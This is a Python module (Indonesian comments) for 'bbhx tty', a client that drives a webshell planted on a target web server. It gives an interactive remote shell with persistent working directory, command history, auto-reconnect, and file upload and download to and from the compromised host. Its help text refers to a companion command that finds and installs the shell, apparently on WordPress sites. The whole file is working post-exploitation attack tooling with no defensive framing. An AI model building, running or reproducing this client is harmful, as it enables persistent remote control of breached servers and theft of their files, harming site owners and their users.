"""bbhx — terminal interaktif (tty) lewat HTTP shell v4 (hybrid Python, stdlib-only).

  python bbhx.py tty -u http://target [--shell URL] [--key K]
  python bbhx.py tty -u http://target --cmd "whoami"      (non-interaktif)

Fitur:
  - cwd persisten: tiap command dikirim dengan param cwd; `cd DIR` di-resolve remote
  - history (default ~/.bbhx_tty_history), panah atas/bawah + edit line (msvcrt/termios)
  - builtin: cd, pwd, clear/cls, help, exit/quit, history
  - download REMOTE [LOCAL] (aksi shell `download`)
  - upload LOCAL [REMOTE_DIR] (aksi shell `upload`, multipart)
  - auto-reconnect: request gagal dicoba ulang (--retries, backoff), sesi lanjut
  - shell URL: --shell URL, atau state file engine PHP:
      <temp>/bbhx_state_<md5(base)>.json -> field shell.url
"""

from __future__ import annotations

import base64
import hashlib
import json
import os
import shlex
import sys
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request
from typing import Any

from .core import BBHX_VERSION

TTY_USAGE = """bbhx tty — terminal interaktif lewat HTTP shell (hybrid Python)

Pemakaian:
  python bbhx.py tty -u URL [opsi]
  python bbhx.py tty -u URL --shell http://target/bbhx.php
  python bbhx.py tty -u URL --cmd "whoami"          (jalanin satu command lalu keluar)

Opsi:
  -u, --url URL         target (base URL; dipakai buat cari state shell kalau --shell kosong)
      --shell URL       URL webshell v4 (mis. http://target/bbhx.php); default dari state
                        <temp>/bbhx_state_<md5(base)>.json field shell.url
      --key KEY         kunci panel shell (opsional; raw cmd gak butuh kunci)
      --cwd DIR         cwd awal remote (default: dideteksi dari shell)
      --cmd CMD         non-interaktif: jalanin satu command, cetak output, exit
      --timeout SEC     timeout HTTP per request (default 20)
      --retries N       percobaan ulang kalau request gagal (default 3)
      --os auto|posix|win  paksa cara resolve cwd (default auto dari output shell)
      --history FILE    file history (default ~/.bbhx_tty_history; '' = matiin)
      --no-raw          paksa input() biasa (tanpa editor line raw)
      --no-color        tanpa warna (diterima; output tty polos)
  -h, --help            bantuan ini

Builtin interaktif:
  cd [DIR]              pindah folder remote (persisten); `cd -` balik ke folder sebelumnya
  pwd                   tampilkan cwd remote yang dilacak
  download REMOTE [LOCAL]   ambil file remote (default nama file saja di folder lokal)
  upload LOCAL [REMOTE_DIR] upload file ke folder remote (default: cwd remote)
  history               lihat history
  clear | cls           bersihin layar
  help | ?              bantuan ini
  exit | quit           keluar

Catatan: `python bbhx.py tty` cuma nyambung ke shell yang sudah ada (--shell / state).
Buat cari & pasang shell dulu: python bbhx.py wp -u URL shell ... / auto.
"""

HELP_LOCAL = """  perintah lokal (diproses bbhx tty):
    cd [DIR]                   pindah folder remote (persisten, `cd -` balik)
    pwd                        cwd remote yang dilacak
    download REMOTE [LOCAL]    ambil file remote
    upload LOCAL [REMOTE_DIR]  kirim file lokal ke folder remote (default cwd)
    history                     lihat history
    clear | cls                bersihin layar
    help | ?                   bantuan ini
    exit | quit                keluar
  selain itu dikirim mentah ke shell remote (cmd + cwd)."""


class TtyArgError(ValueError):
    pass


def _norm_base(url: str) -> str:
    url = str(url or "").strip()
    if url and not url.lower().startswith(("http://", "https://")):
        url = "http://" + url
    return url.rstrip("/")


def state_file(base: str) -> str:
    """Path state file engine PHP: sys_get_temp_dir()/bbhx_state_<md5(base)>.json."""
    b = _norm_base(base)
    h = hashlib.md5(b.encode("utf-8")).hexdigest()
    return os.path.join(tempfile.gettempdir(), "bbhx_state_" + h + ".json")


def load_state_shell(base: str) -> str | None:
    f = state_file(base)
    try:
        with open(f, "r", encoding="utf-8", errors="replace") as fh:
            j = json.load(fh)
    except Exception:
        return None
    if isinstance(j, dict):
        sh = j.get("shell")
        if isinstance(sh, dict) and isinstance(sh.get("url"), str) and sh["url"].strip():
            return sh["url"].strip()
    return None


def _q(action: str, params: dict[str, Any] | None = None, key: str = "") -> str:
    q = "bbhx=" + urllib.parse.quote(str(action), safe="")
    for k, v in (params or {}).items():
        if v is None or v == "":
            continue
        q += "&" + urllib.parse.quote(str(k), safe="") + "=" + urllib.parse.quote(str(v), safe="")
    if key:
        q += "&k=" + urllib.parse.quote(str(key), safe="")
    return q


def shell_url(base_url: str, action: str, params: dict[str, Any] | None = None, key: str = "") -> str:
    return base_url + ("&" if "?" in base_url else "?") + _q(action, params, key)


def _is_path_line(line: str) -> bool:
    s = line.strip()
    if not s:
        return False
    low = s.lower()
    bad = ("not recognized", "is not recognized", "tidak dikenali", "no such file", "cannot access", "command not found",
           "permission denied", "access is denied", "the system cannot find", "syntax error", "not found")
    if any(b in low for b in bad):
        return False
    if s.startswith("/"):
        return True
    if len(s) >= 3 and s[0].isalpha() and s[1] == ":" and s[2] in ("\\", "/"):
        return True
    return s.startswith("\\\\")


def _extract_path(out: str) -> str:
    lines = [ln.strip() for ln in (out or "").replace("\r", "\n").split("\n") if ln.strip()]
    for ln in reversed(lines):
        if _is_path_line(ln):
            return ln
    return ""


def _win_quote(s: str) -> str:
    return '"' + str(s).replace('"', '\\"') + '"'


class ShellHttp:
    """Klien HTTP tipis buat aksi shell v4 (cmd/php/upload/download) + retry otomatis."""

    def __init__(self, base_url: str, key: str = "", timeout: float = 20.0, retries: int = 3, quiet: bool = False):
        self.url = str(base_url).strip()
        self.key = str(key or "")
        self.timeout = max(1.0, float(timeout))
        self.retries = max(1, int(retries))
        self.quiet = quiet

    def _warn(self, msg: str) -> None:
        if not self.quiet:
            sys.stderr.write("  [!] " + msg + "\n")
            sys.stderr.flush()

    def _raw(self, url: str, data: bytes | None = None, headers: dict[str, str] | None = None) -> tuple[int, bytes]:
        last: Exception | None = None
        for attempt in range(1, self.retries + 1):
            req = urllib.request.Request(url, data=data, headers=headers or {})
            try:
                with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                    return int(getattr(resp, "status", None) or resp.getcode() or 200), resp.read()
            except urllib.error.HTTPError as e:
                try:
                    body = e.read()
                except Exception:
                    body = b""
                # HTTP 4xx/5xx dari shell (mis. 400/404/500 JSON) = respons valid, bukan gangguan jaringan
                return int(e.code), body
            except Exception as e:  # URLError / timeout / connection reset
                last = e
                if attempt < self.retries:
                    wait = min(2.0, 0.4 * attempt)
                    self._warn(f"koneksi gagal ({e}); coba lagi {attempt}/{self.retries - 1} dalam {wait:.1f}s...")
                    time.sleep(wait)
        raise ConnectionError(f"request gagal setelah {self.retries}x: {last}")

    def request_bytes(self, action: str, params: dict[str, Any] | None = None, data: bytes | None = None,
                      headers: dict[str, str] | None = None) -> tuple[int, bytes]:
        return self._raw(shell_url(self.url, action, params, self.key), data=data, headers=headers)

    def request_text(self, action: str, params: dict[str, Any] | None = None) -> tuple[int, str]:
        code, body = self.request_bytes(action, params)
        return code, body.decode("utf-8", errors="replace")

    def request_json(self, action: str, params: dict[str, Any] | None = None) -> tuple[int, Any]:
        code, txt = self.request_text(action, params)
        try:
            return code, json.loads(txt)
        except Exception:
            return code, None

    # ------------------------------------------------------------------ aksi
    def cmd(self, command: str, cwd: str = "") -> str:
        params: dict[str, Any] = {"c": command}
        if cwd:
            params["cwd"] = cwd
        code, txt = self.request_text("cmd", params)
        if code != 200:
            return f"[shell HTTP {code}] {txt[:300]}"
        return txt

    def verify(self) -> bool:
        tok = "BBHX_OK_" + os.urandom(5).hex()
        code = "echo '" + tok + "';"
        try:
            c1, t1 = self.request_text("php", {"c": base64.b64encode(code.encode("utf-8")).decode("ascii")})
            if c1 == 200 and tok in t1:
                return True
            c2, t2 = self.request_text("cmd", {"c": "echo " + tok})
            return c2 == 200 and tok in t2
        except Exception:
            return False

    def download(self, remote_path: str) -> tuple[int, bytes]:
        return self.request_bytes("download", {"f": remote_path})

    def upload(self, local_path: str, remote_dir: str, remote_name: str | None = None) -> tuple[int, Any]:
        with open(local_path, "rb") as fh:
            data = fh.read()
        name = remote_name or os.path.basename(local_path.replace("\\", "/"))
        boundary = "----bbhx" + os.urandom(8).hex()
        head = (
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="file"; filename="{name}"\r\n'
            "Content-Type: application/octet-stream\r\n\r\n"
        ).encode("utf-8")
        tail = f"\r\n--{boundary}--\r\n".encode("ascii")
        body = head + data + tail
        code, raw = self.request_bytes(
            "upload", {"d": remote_dir, "name": name}, data=body,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}", "Content-Length": str(len(body))},
        )
        try:
            j = json.loads(raw.decode("utf-8", errors="replace"))
        except Exception:
            j = None
        return code, j


class TtySession:
    def __init__(self, client: ShellHttp, cwd: str = "", os_mode: str = "auto"):
        self.client = client
        self.cwd = str(cwd or "").strip()
        self.prev_cwd = ""
        self.os_mode = os_mode if os_mode in ("auto", "posix", "win") else "auto"
        self.is_win: bool | None = True if self.os_mode == "win" else (False if self.os_mode == "posix" else None)

    def _looks_win(self, path: str) -> bool:
        return bool(path) and ((len(path) >= 3 and path[0].isalpha() and path[1] == ":" and path[2] in ("\\", "/")) or path.startswith("\\\\"))

    def detect_cwd(self) -> str:
        """Cek cwd remote: `pwd` (POSIX) atau `cd` (Windows)."""
        if self.os_mode != "win":
            p = _extract_path(self.client.cmd("pwd"))
            if p.startswith("/"):
                self.is_win = False
                return p
        if self.os_mode != "posix":
            p2 = _extract_path(self.client.cmd("cd"))
            if self._looks_win(p2):
                self.is_win = True
                return p2
        if self.os_mode == "auto":
            # coba marker %CD% (Windows) / $PWD (POSIX) kalau pwd/cd gak jelas
            p3 = _extract_path(self.client.cmd("echo %CD%"))
            if self._looks_win(p3):
                self.is_win = True
                return p3
            p4 = _extract_path(self.client.cmd("echo $PWD"))
            if p4.startswith("/"):
                self.is_win = False
                return p4
        return ""

    def _win_now(self) -> bool:
        if self.is_win is not None:
            return self.is_win
        self.is_win = self._looks_win(self.cwd)
        return self.is_win

    def cd(self, target: str) -> tuple[bool, str]:
        target = str(target or "").strip()
        if target == "-":
            if not self.prev_cwd:
                return False, "cd: belum ada folder sebelumnya"
            old, self.cwd = self.cwd, self.prev_cwd
            self.prev_cwd = old
            return True, self.cwd
        win = self._win_now()
        if target == "":
            remote = "cd" if win else "cd && pwd"
        elif win:
            remote = "cd /d " + _win_quote(target) + " && cd"
        else:
            remote = "cd " + shlex.quote(target) + " && pwd"
        out = self.client.cmd(remote, self.cwd if not (win and target.startswith(("/", "\\"))) else "")
        p = _extract_path(out)
        if p:
            self.prev_cwd = self.cwd
            self.cwd = p
            self.is_win = self._looks_win(p) if self.os_mode == "auto" else self.is_win
            return True, p
        return False, (out.strip() or "cd gagal")

    def run(self, command: str) -> str:
        return self.client.cmd(command, self.cwd)

    def refresh_cwd(self) -> None:
        win = self._win_now()
        out = self.client.cmd("cd" if win else "pwd", self.cwd)
        p = _extract_path(out)
        if p:
            self.cwd = p

    def prompt(self) -> str:
        return (self.cwd + " $ ") if self.cwd else "bbhx$ "

    def download(self, remote: str, local: str = "") -> str:
        remote = remote.strip()
        if remote == "":
            return "download: butuh path remote: download REMOTE [LOCAL]"
        if local == "":
            name = remote.replace("\\", "/").rstrip("/").rsplit("/", 1)[-1]
            if not name or name in (".", ".."):
                return "download: nama file remote gak jelas; kasih LOCAL"
            local = name
        code, data = self.client.download(remote)
        if code != 200:
            return f"download gagal (HTTP {code}): {data[:200].decode('utf-8', errors='replace')}"
        try:
            with open(local, "wb") as fh:
                fh.write(data)
        except OSError as e:
            return f"download: gagal nulis lokal {local}: {e}"
        return f"  [ok] {remote} -> {local} ({len(data)} byte)"

    def upload(self, local: str, remote_dir: str = "") -> str:
        local = local.strip().strip('"')
        if local == "":
            return "upload: butuh file lokal: upload LOCAL [REMOTE_DIR]"
        if not os.path.isfile(local):
            return f"upload: file lokal gak ada: {local}"
        rdir = remote_dir.strip() or self.cwd
        if rdir == "":
            rdir = "."
        try:
            code, j = self.client.upload(local, rdir)
        except OSError as e:
            return f"upload: gagal baca {local}: {e}"
        if isinstance(j, dict) and j.get("ok"):
            return f"  [ok] {local} -> {j.get('path', rdir)} ({j.get('size', '?')} byte)"
        err = j.get("error") if isinstance(j, dict) else f"respons bukan JSON (HTTP {code})"
        return f"upload gagal (HTTP {code}): {err}"


# ------------------------------------------------------------------ line editor & history

def _history_path(cli: str | None) -> str:
    if cli is not None:
        return cli
    env = os.environ.get("BBHX_TTY_HISTORY")
    if env is not None:
        return env
    return os.path.join(os.path.expanduser("~"), ".bbhx_tty_history")


def load_history(path: str, limit: int = 500) -> list[str]:
    if not path or not os.path.isfile(path):
        return []
    try:
        with open(path, "r", encoding="utf-8", errors="replace") as fh:
            lines = [ln.rstrip("\r\n") for ln in fh]
    except OSError:
        return []
    lines = [ln for ln in lines if ln.strip() != ""]
    return lines[-limit:]


def add_history(path: str, hist: list[str], line: str) -> None:
    line = line.rstrip("\r\n")
    if line.strip() == "":
        return
    if hist and hist[-1] == line:
        return
    hist.append(line)
    if len(hist) > 500:
        del hist[: len(hist) - 500]
    if not path:
        return
    try:
        with open(path, "a", encoding="utf-8") as fh:
            fh.write(line + "\n")
    except OSError:
        pass


def read_line_plain(prompt: str) -> str | None:
    try:
        return input(prompt)
    except EOFError:
        return None


def _redraw(out: Any, prompt: str, buf: list[str], pos: int, prev_len: int) -> int:
    line = "".join(buf)
    total = len(prompt) + len(line)
    out.write("\r" + prompt + line)
    if prev_len > total:
        out.write(" " * (prev_len - total))
    tail = len(line) - pos
    if tail > 0:
        out.write("\b" * tail)
    out.flush()
    return total


def _read_key_posix(fd: int) -> str:
    import select

    b = os.read(fd, 1)
    if not b:
        return "EOF"
    if b == b"\x1b":
        seq = b""
        while len(seq) < 2:
            r, _, _ = select.select([fd], [], [], 0.03)
            if not r:
                break
            seq += os.read(fd, 1)
        if seq == b"[A":
            return "UP"
        if seq == b"[B":
            return "DOWN"
        if seq == b"[C":
            return "RIGHT"
        if seq == b"[D":
            return "LEFT"
        if seq in (b"[H", b"OH", b"[1~", b"[7~"):
            return "HOME"
        if seq in (b"[F", b"OF", b"[4~", b"[8~"):
            return "END"
        if seq in (b"[3~", b"[2~"):
            return "DEL"
        return "ESC"
    if b in (b"\r", b"\n"):
        return "ENTER"
    if b in (b"\x7f", b"\x08"):
        return "BACKSPACE"
    if b == b"\x03":
        return "CTRL_C"
    if b == b"\x04":
        return "CTRL_D"
    if b == b"\x01":
        return "HOME"
    if b == b"\x05":
        return "END"
    if b == b"\x15":
        return "KILL_LINE"
    if b == b"\x17":
        return "KILL_WORD"
    if b == b"\t":
        return "TAB"
    code = b[0]
    if code < 0x80:
        return b.decode("ascii", errors="replace")
    need = 1 if code < 0xE0 else (2 if code < 0xF0 else 3)
    rest = b""
    for _ in range(need):
        rest += os.read(fd, 1)
    return (b + rest).decode("utf-8", errors="replace")


def _read_key_win() -> str:
    import msvcrt

    ch = msvcrt.getwch()
    if ch in ("\x00", "\xe0"):
        ch2 = msvcrt.getwch()
        return {"H": "UP", "P": "DOWN", "K": "LEFT", "M": "RIGHT", "G": "HOME", "O": "END", "S": "DEL"}.get(ch2, "ESC")
    if ch == "\r":
        return "ENTER"
    if ch in ("\x08", "\x7f"):
        return "BACKSPACE"
    if ch == "\x03":
        return "CTRL_C"
    if ch == "\x04":
        return "CTRL_D"
    if ch == "\x1b":
        return "ESC"
    if ch == "\t":
        return "TAB"
    if ch == "\x15":
        return "KILL_LINE"
    return ch


def read_line_raw(prompt: str, hist: list[str]) -> str | None:
    """Line editor raw: panah kiri/kanan/atas/bawah, Home/End, Del, Backspace, Ctrl+C/D, Ctrl+U/W."""
    out = sys.stdout
    buf: list[str] = []
    pos = 0
    hidx = len(hist)
    saved = ""
    prev_len = 0
    prev_len = _redraw(out, prompt, buf, pos, prev_len)
    try:
        if os.name == "nt":
            next_key = _read_key_win
        else:
            import termios
            import tty as _tty

            fd = sys.stdin.fileno()
            old = termios.tcgetattr(fd)

            def next_key() -> str:
                return _read_key_posix(fd)

        if os.name == "nt":
            while True:
                k = next_key()
                if k == "ENTER":
                    out.write("\n")
                    out.flush()
                    return "".join(buf)
                if k == "CTRL_C":
                    out.write("^C\n")
                    out.flush()
                    raise KeyboardInterrupt
                if k == "CTRL_D":
                    if not buf:
                        out.write("\n")
                        out.flush()
                        return None
                    continue
                if k == "UP":
                    if hidx > 0:
                        if hidx == len(hist):
                            saved = "".join(buf)
                        hidx -= 1
                        buf = list(hist[hidx])
                        pos = len(buf)
                elif k == "DOWN":
                    if hidx < len(hist):
                        hidx += 1
                        buf = list(saved if hidx == len(hist) else hist[hidx])
                        pos = len(buf)
                elif k == "LEFT":
                    if pos > 0:
                        pos -= 1
                elif k == "RIGHT":
                    if pos < len(buf):
                        pos += 1
                elif k == "HOME":
                    pos = 0
                elif k == "END":
                    pos = len(buf)
                elif k == "BACKSPACE":
                    if pos > 0:
                        del buf[pos - 1]
                        pos -= 1
                elif k == "DEL":
                    if pos < len(buf):
                        del buf[pos]
                elif k == "KILL_LINE":
                    del buf[pos:]
                elif k == "KILL_WORD":
                    start = pos
                    while start > 0 and buf[start - 1] == " ":
                        start -= 1
                    while start > 0 and buf[start - 1] != " ":
                        start -= 1
                    del buf[start:pos]
                    pos = start
                elif k in ("ESC", "TAB", "EOF"):
                    continue
                elif isinstance(k, str) and k >= " ":
                    for ch in k:
                        buf.insert(pos, ch)
                        pos += 1
                prev_len = _redraw(out, prompt, buf, pos, prev_len)
        else:
            _tty.setcbreak(fd)
            try:
                while True:
                    k = next_key()
                    if k == "ENTER":
                        out.write("\n")
                        out.flush()
                        return "".join(buf)
                    if k == "CTRL_C":
                        out.write("^C\n")
                        out.flush()
                        raise KeyboardInterrupt
                    if k == "CTRL_D":
                        if not buf:
                            out.write("\n")
                            out.flush()
                            return None
                        continue
                    if k == "UP":
                        if hidx > 0:
                            if hidx == len(hist):
                                saved = "".join(buf)
                            hidx -= 1
                            buf = list(hist[hidx])
                            pos = len(buf)
                    elif k == "DOWN":
                        if hidx < len(hist):
                            hidx += 1
                            buf = list(saved if hidx == len(hist) else hist[hidx])
                            pos = len(buf)
                    elif k == "LEFT":
                        if pos > 0:
                            pos -= 1
                    elif k == "RIGHT":
                        if pos < len(buf):
                            pos += 1
                    elif k == "HOME":
                        pos = 0
                    elif k == "END":
                        pos = len(buf)
                    elif k == "BACKSPACE":
                        if pos > 0:
                            del buf[pos - 1]
                            pos -= 1
                    elif k == "DEL":
                        if pos < len(buf):
                            del buf[pos]
                    elif k == "KILL_LINE":
                        del buf[pos:]
                    elif k == "KILL_WORD":
                        start = pos
                        while start > 0 and buf[start - 1] == " ":
                            start -= 1
                        while start > 0 and buf[start - 1] != " ":
                            start -= 1
                        del buf[start:pos]
                        pos = start
                    elif k in ("ESC", "TAB", "EOF"):
                        continue
                    elif isinstance(k, str) and k >= " ":
                        for ch in k:
                            buf.insert(pos, ch)
                            pos += 1
                    prev_len = _redraw(out, prompt, buf, pos, prev_len)
            finally:
                termios.tcsetattr(fd, termios.TCSADRAIN, old)
    except KeyboardInterrupt:
        raise
    except Exception:
        # terminal gak mendukung raw mode: balik ke input() biasa
        try:
            out.write("\n")
            out.flush()
        except Exception:
            pass
        return read_line_plain(prompt)


def _history_path(cli: str | None) -> str:
    if cli is not None:
        return cli
    env = os.environ.get("BBHX_TTY_HISTORY")
    if env is not None:
        return env
    return os.path.join(os.path.expanduser("~"), ".bbhx_tty_history")


# ------------------------------------------------------------------ args & main

def parse_tty_args(argv: list[str]) -> dict[str, Any]:
    args = [a for a in argv if a not in ("--no-color",)]
    if args and args[0] == "tty":
        args = args[1:]
    opts: dict[str, Any] = {
        "url": "", "shell": "", "key": "", "cwd": "", "cmd": None, "timeout": 20.0,
        "retries": 3, "os": "auto", "history": None, "no_raw": False, "help": False,
    }
    i = 0
    n = len(args)

    def need(opt: str) -> str:
        nonlocal i
        if i + 1 >= n:
            raise TtyArgError(f"opsi {opt} butuh nilai")
        i += 1
        return args[i]

    while i < n:
        a = args[i]
        if a in ("-h", "--help"):
            opts["help"] = True
        elif a in ("-u", "--url"):
            opts["url"] = need(a)
        elif a in ("--shell", "--shell-url", "-s"):
            opts["shell"] = need(a)
        elif a == "--key":
            opts["key"] = need(a)
        elif a == "--cwd":
            opts["cwd"] = need(a)
        elif a == "--cmd":
            opts["cmd"] = need(a)
        elif a == "--timeout":
            v = need(a)
            try:
                opts["timeout"] = float(v)
            except ValueError:
                raise TtyArgError(f"--timeout harus angka: {v}")
            if opts["timeout"] <= 0:
                raise TtyArgError("--timeout harus > 0")
        elif a == "--retries":
            v = need(a)
            try:
                opts["retries"] = int(v)
            except ValueError:
                raise TtyArgError(f"--retries harus angka: {v}")
            if opts["retries"] < 1:
                raise TtyArgError("--retries minimal 1")
        elif a == "--os":
            v = need(a).lower()
            if v not in ("auto", "posix", "win"):
                raise TtyArgError("--os harus auto|posix|win")
            opts["os"] = v
        elif a == "--history":
            opts["history"] = need(a)
        elif a == "--no-raw":
            opts["no_raw"] = True
        elif a == "--no-color":
            pass
        elif a.startswith("-"):
            raise TtyArgError(f"opsi tidak dikenal: {a}")
        elif not opts["url"]:
            opts["url"] = a
        else:
            raise TtyArgError(f"argumen berlebih: {a}")
        i += 1
    return opts


def _resolve_shell(opts: dict[str, Any]) -> tuple[str | None, str]:
    """Return (shell_url, error)."""
    if opts["shell"]:
        return str(opts["shell"]).strip(), ""
    if not opts["url"]:
        return None, "butuh -u URL atau --shell URL"
    base = _norm_base(opts["url"])
    u = load_state_shell(base)
    if u:
        return u, ""
    return None, (f"shell belum ada di state ({state_file(base)}) — kasih --shell URL, "
                  "atau jalanin dulu: python bbhx.py wp -u URL auto/shell")


def _print_help(stream: Any = None) -> None:
    (stream or sys.stdout).write(TTY_USAGE)


def run_tty(argv: list[str], root: str = "") -> int:
    try:
        opts = parse_tty_args(argv)
    except TtyArgError as e:
        sys.stderr.write("tty: " + str(e) + "\n\n" + TTY_USAGE)
        return 1
    if opts["help"]:
        _print_help()
        return 0
    surl, err = _resolve_shell(opts)
    if not surl:
        sys.stderr.write("tty: " + err + "\n")
        return 1
    if not surl.lower().startswith(("http://", "https://")):
        surl = "http://" + surl
    client = ShellHttp(surl, key=opts["key"], timeout=opts["timeout"], retries=opts["retries"], quiet=bool(opts["cmd"] is not None))
    try:
        if not client.verify():
            sys.stderr.write(f"tty: shell gak merespons / bukan webshell v4: {surl}\n")
            return 1
    except Exception as e:
        sys.stderr.write(f"tty: gagal nyambung ke shell ({surl}): {e}\n")
        return 1

    sess = TtySession(client, cwd=opts["cwd"], os_mode=opts["os"])
    try:
        if sess.cwd == "":
            sess.cwd = sess.detect_cwd()
    except Exception as e:
        sys.stderr.write(f"tty: gagal deteksi cwd: {e}\n")

    # non-interaktif: --cmd
    if opts["cmd"] is not None:
        try:
            out = sess.run(str(opts["cmd"]))
        except Exception as e:
            sys.stderr.write(f"tty: command gagal: {e}\n")
            return 1
        if out:
            sys.stdout.write(out if out.endswith("\n") else out + "\n")
        return 0

    # interaktif
    hist_path = _history_path(opts["history"])
    hist = load_history(hist_path)
    use_raw = (not opts["no_raw"]) and sys.stdin.isatty() and sys.stdout.isatty()
    sys.stdout.write(f"bbhx tty v{BBHX_VERSION} -> {surl}\n")
    if sess.cwd:
        sys.stdout.write(f"cwd: {sess.cwd}\n")
    sys.stdout.write("ketik 'help' buat builtin, 'exit' buat keluar\n")
    sys.stdout.flush()

    while True:
        try:
            line = read_line_raw(sess.prompt(), hist) if use_raw else read_line_plain(sess.prompt())
        except KeyboardInterrupt:
            sys.stdout.write("\n")
            sys.stdout.flush()
            continue
        if line is None:
            break
        raw = line.strip()
        if raw == "":
            continue
        add_history(hist_path, hist, line)
        low = raw.lower()
        if low in ("exit", "quit", "logout", "bye"):
            break
        if low in ("help", "?"):
            sys.stdout.write(HELP_LOCAL + "\n")
            continue
        if low in ("clear", "cls"):
            sys.stdout.write("\x1b[2J\x1b[H" if os.name != "nt" else "\x1b[2J\x1b[H")
            sys.stdout.flush()
            continue
        if low == "history":
            for idx, h in enumerate(hist, 1):
                sys.stdout.write(f"{idx:4d}  {h}\n")
            continue
        if low == "reconnect":
            okv = False
            try:
                okv = client.verify()
            except Exception as e:
                sys.stderr.write(f"  [!] reconnect gagal: {e}\n")
            if okv:
                sys.stdout.write("  [ok] shell merespons lagi\n")
                try:
                    sess.refresh_cwd()
                except Exception:
                    pass
            else:
                sys.stderr.write("  [-] shell masih gak merespons\n")
            continue
        if raw == "cd" or low.startswith("cd ") or low.startswith("cd\t"):
            arg = raw[2:].strip()
            if len(arg) >= 2 and arg[0] == arg[-1] and arg[0] in ("'", '"'):
                arg = arg[1:-1]
            try:
                okc, msg = sess.cd(arg)
            except Exception as e:
                sys.stderr.write(f"  [!] cd gagal: {e}\n")
                continue
            if not okc:
                sys.stderr.write("  " + msg + "\n")
            continue
        if low == "pwd":
            if sess.cwd == "":
                try:
                    sess.cwd = sess.detect_cwd()
                except Exception:
                    pass
            sys.stdout.write((sess.cwd or "?") + "\n")
            continue
        if low.startswith("download ") or low.startswith("get "):
            parts = raw.split()
            try:
                sys.stdout.write(sess.download(parts[1], parts[2] if len(parts) > 2 else "") + "\n")
            except Exception as e:
                sys.stderr.write(f"  [!] download gagal: {e}\n")
            continue
        if low.startswith("upload ") or low.startswith("put "):
            parts = raw.split()
            try:
                sys.stdout.write(sess.upload(parts[1], parts[2] if len(parts) > 2 else "") + "\n")
            except Exception as e:
                sys.stderr.write(f"  [!] upload gagal: {e}\n")
            continue
        # command remote biasa
        try:
            out = sess.run(line)
        except Exception as e:
            sys.stderr.write(f"  [!] koneksi gagal: {e} (coba 'reconnect', sesi tetap jalan)\n")
            continue
        if out:
            sys.stdout.write(out if out.endswith("\n") else out + "\n")
        try:
            sess.refresh_cwd()
        except Exception:
            pass
    sys.stdout.write("bye\n")
    return 0
